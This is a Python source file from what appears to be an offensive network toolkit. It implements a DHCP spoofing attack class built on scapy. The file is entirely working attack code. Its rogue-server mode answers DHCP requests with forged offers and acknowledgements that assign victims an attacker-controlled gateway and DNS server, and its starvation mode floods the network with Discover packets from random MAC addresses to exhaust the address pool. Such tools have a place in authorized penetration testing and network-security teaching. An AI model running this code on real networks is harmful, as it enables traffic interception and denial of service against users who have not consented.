"""
DHCP Spoofing attack implementation.

Provides rogue DHCP server and DHCP starvation attack modes.
"""

from typing import Optional
import random

from rich.console import Console
from scapy.all import (
    BOOTP, DHCP, Ether, IP, UDP,
    sniff, sendp, get_if_hwaddr, RandMAC, conf
)

from pypathfinder.attacks.base import BaseAttack

console = Console()


class DHCPSpoofer(BaseAttack):
    """
    DHCP Spoofing attack.
    
    Modes:
    - rogue: Act as a rogue DHCP server, assigning attacker-controlled
             network settings to victims
    - starvation: Exhaust the DHCP pool by sending many requests with
                  random MAC addresses
    """
    
    name = "DHCP Spoofer"
    description = "Rogue DHCP server or pool exhaustion attack"
    
    def __init__(
        self,
        interface: str,
        server_ip: str,
        gateway: str,
        dns_server: str = "8.8.8.8",
        mode: str = "rogue",
        subnet_mask: str = "255.255.255.0",
        lease_time: int = 86400,
        ip_pool_start: str = "",
        ip_pool_end: str = ""
    ):
        """
        Initialize DHCP Spoofer.
        
        Args:
            interface: Network interface to use
            server_ip: IP address to use as DHCP server
            gateway: Gateway IP to assign to victims
            dns_server: DNS server IP to assign
            mode: Attack mode - "rogue" or "starvation"
            subnet_mask: Subnet mask to assign
            lease_time: DHCP lease time in seconds
            ip_pool_start: Start of IP pool for rogue mode
            ip_pool_end: End of IP pool for rogue mode
        """
        super().__init__(interface)
        self.server_ip = server_ip
        self.gateway = gateway
        self.dns_server = dns_server
        self.mode = mode.lower()
        self.subnet_mask = subnet_mask
        self.lease_time = lease_time
        
        # IP pool management for rogue mode
        self.ip_pool_start = ip_pool_start
        self.ip_pool_end = ip_pool_end
        self._assigned_ips: dict[str, str] = {}  # MAC -> IP
        self._next_ip: Optional[int] = None
        
        # Get our MAC
        self._our_mac: Optional[str] = None
    
    def _ip_to_int(self, ip: str) -> int:
        """Convert IP string to integer."""
        parts = [int(p) for p in ip.split(".")]
        return (parts[0] << 24) + (parts[1] << 16) + (parts[2] << 8) + parts[3]
    
    def _int_to_ip(self, num: int) -> str:
        """Convert integer to IP string."""
        return f"{(num >> 24) & 255}.{(num >> 16) & 255}.{(num >> 8) & 255}.{num & 255}"
    
    def _get_next_ip(self) -> Optional[str]:
        """Get next available IP from the pool."""
        if not self.ip_pool_start or not self.ip_pool_end:
            # Auto-generate based on server IP
            base = ".".join(self.server_ip.split(".")[:3])
            if self._next_ip is None:
                self._next_ip = 100
            ip = f"{base}.{self._next_ip}"
            self._next_ip += 1
            if self._next_ip > 254:
                self._next_ip = 100
            return ip
        
        if self._next_ip is None:
            self._next_ip = self._ip_to_int(self.ip_pool_start)
        
        end = self._ip_to_int(self.ip_pool_end)
        if self._next_ip > end:
            return None  # Pool exhausted
        
        ip = self._int_to_ip(self._next_ip)
        self._next_ip += 1
        return ip
    
    def _setup(self):
        """Setup DHCP spoofer."""
        try:
            self._our_mac = get_if_hwaddr(self.interface)
        except Exception as e:
            raise RuntimeError(f"Could not get MAC for {self.interface}: {e}")
        
        console.print(f"[dim]Our MAC: {self._our_mac}[/dim]")
        console.print(f"[dim]Server IP: {self.server_ip}[/dim]")
        console.print(f"[dim]Mode: {self.mode}[/dim]")
    
    def _run(self):
        """Run the DHCP attack."""
        if self.mode == "rogue":
            self._run_rogue()
        elif self.mode == "starvation":
            self._run_starvation()
        else:
            console.print(f"[red]Unknown mode: {self.mode}[/red]")
    
    def _run_rogue(self):
        """Run rogue DHCP server mode."""
        console.print("\n[bold cyan]Rogue DHCP Server active[/bold cyan]")
        console.print(f"  [dim]Server IP:[/dim] {self.server_ip}")
        console.print(f"  [dim]Gateway:[/dim] {self.gateway}")
        console.print(f"  [dim]DNS:[/dim] {self.dns_server}")
        console.print(f"  [dim]Subnet:[/dim] {self.subnet_mask}\n")
        
        console.print("[dim]Listening for DHCP Discover packets...[/dim]\n")
        
        # Sniff for DHCP packets
        sniff(
            iface=self.interface,
            filter="udp and (port 67 or port 68)",
            prn=self._process_dhcp_packet,
            store=False,
            stop_filter=lambda _: not self.running
        )
    
    def _process_dhcp_packet(self, packet):
        """Process incoming DHCP packets."""
        try:
            if not packet.haslayer(DHCP):
                return
            
            dhcp_options = dict([
                opt if isinstance(opt, tuple) else (opt, None)
                for opt in packet[DHCP].options
            ])
            
            msg_type = dhcp_options.get("message-type")
            client_mac = packet[Ether].src
            xid = packet[BOOTP].xid
            
            if msg_type == 1:  # DHCP Discover
                console.print(f"[yellow]DHCP Discover from {client_mac}[/yellow]")
                self._send_offer(client_mac, xid)
                
            elif msg_type == 3:  # DHCP Request
                console.print(f"[yellow]DHCP Request from {client_mac}[/yellow]")
                self._send_ack(client_mac, xid)
                
        except Exception as e:
            self.stats.errors.append(str(e))
    
    def _send_offer(self, client_mac: str, xid: int):
        """Send DHCP Offer to client."""
        # Get an IP for this client
        if client_mac in self._assigned_ips:
            offered_ip = self._assigned_ips[client_mac]
        else:
            offered_ip = self._get_next_ip()
            if not offered_ip:
                console.print("[red]IP pool exhausted[/red]")
                return
            self._assigned_ips[client_mac] = offered_ip
        
        # Build DHCP Offer
        offer = Ether(dst=client_mac, src=self._our_mac) / \
                IP(src=self.server_ip, dst="255.255.255.255") / \
                UDP(sport=67, dport=68) / \
                BOOTP(
                    op=2,  # Reply
                    yiaddr=offered_ip,
                    siaddr=self.server_ip,
                    chaddr=bytes.fromhex(client_mac.replace(":", "")),
                    xid=xid
                ) / \
                DHCP(options=[
                    ("message-type", "offer"),
                    ("server_id", self.server_ip),
                    ("lease_time", self.lease_time),
                    ("subnet_mask", self.subnet_mask),
                    ("router", self.gateway),
                    ("name_server", self.dns_server),
                    "end"
                ])
        
        sendp(offer, iface=self.interface, verbose=False)
        self.stats.packets_sent += 1
        
        console.print(
            f"[green]Sent DHCP Offer:[/green] {client_mac} → "
            f"[cyan]{offered_ip}[/cyan]"
        )
    
    def _send_ack(self, client_mac: str, xid: int):
        """Send DHCP ACK to client."""
        # Get the assigned IP
        assigned_ip = self._assigned_ips.get(client_mac)
        if not assigned_ip:
            assigned_ip = self._get_next_ip()
            if not assigned_ip:
                return
            self._assigned_ips[client_mac] = assigned_ip
        
        # Build DHCP ACK
        ack = Ether(dst=client_mac, src=self._our_mac) / \
              IP(src=self.server_ip, dst="255.255.255.255") / \
              UDP(sport=67, dport=68) / \
              BOOTP(
                  op=2,
                  yiaddr=assigned_ip,
                  siaddr=self.server_ip,
                  chaddr=bytes.fromhex(client_mac.replace(":", "")),
                  xid=xid
              ) / \
              DHCP(options=[
                  ("message-type", "ack"),
                  ("server_id", self.server_ip),
                  ("lease_time", self.lease_time),
                  ("subnet_mask", self.subnet_mask),
                  ("router", self.gateway),
                  ("name_server", self.dns_server),
                  "end"
              ])
        
        sendp(ack, iface=self.interface, verbose=False)
        self.stats.packets_sent += 1
        
        console.print(
            f"[green]Sent DHCP ACK:[/green] {client_mac} → "
            f"[cyan]{assigned_ip}[/cyan] (Gateway: {self.gateway})"
        )
    
    def _run_starvation(self):
        """Run DHCP starvation attack."""
        console.print("\n[bold cyan]DHCP Starvation Attack active[/bold cyan]")
        console.print("[dim]Sending DHCP Discover packets with random MACs...[/dim]\n")
        
        while self.running and not self._stop_event.is_set():
            try:
                # Generate random MAC
                random_mac = str(RandMAC())
                
                # Build DHCP Discover
                discover = Ether(dst="ff:ff:ff:ff:ff:ff", src=random_mac) / \
                          IP(src="0.0.0.0", dst="255.255.255.255") / \
                          UDP(sport=68, dport=67) / \
                          BOOTP(
                              chaddr=bytes.fromhex(random_mac.replace(":", "")),
                              xid=random.randint(1, 0xFFFFFFFF)
                          ) / \
                          DHCP(options=[
                              ("message-type", "discover"),
                              "end"
                          ])
                
                sendp(discover, iface=self.interface, verbose=False)
                self.stats.packets_sent += 1
                
                if self.stats.packets_sent % 10 == 0:
                    console.print(
                        f"\r[dim]Discover packets sent: {self.stats.packets_sent}[/dim]",
                        end=""
                    )
                
                # Small delay to avoid overwhelming
                self._stop_event.wait(0.1)
                
            except Exception as e:
                self.stats.errors.append(str(e))
        
        console.print()
    
    def _cleanup(self):
        """Cleanup DHCP spoofer."""
        console.print(f"[dim]Assigned IPs: {len(self._assigned_ips)}[/dim]")
